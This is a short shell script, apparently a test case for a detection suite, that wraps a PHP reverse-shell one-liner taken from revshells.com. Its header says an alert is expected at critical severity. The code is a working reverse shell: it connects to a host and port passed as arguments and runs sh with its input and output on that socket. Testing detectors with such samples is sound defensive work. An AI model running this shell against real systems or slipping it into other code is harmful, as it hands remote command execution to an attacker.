#!/bin/sh
# @file php-exec-fd3.sh
# @brief Php connects and runs sh with its descriptors redirected to descriptor 3, where the connection is expected to be.
# @author Santiago Caicedo
#
# source: revshells.com, PHP exec
# mode: reverse-tcp
# needs: php
# expect: alert
# severity: critical

# The technique takes for granted that the connection is descriptor 3, the first one free in a php that has
# opened nothing else. A php with extensions that open files of their own puts it elsewhere, and then there
# is no shell: status 77 says so.
exec php -r '$sock=fsockopen($argv[1],(int)$argv[2]);
if ("socket:[".fstat($sock)["ino"]."]"!==(string)@readlink("/proc/self/fd/3")) exit(77);
exec("sh <&3 >&3 2>&3");' "$1" "$2"
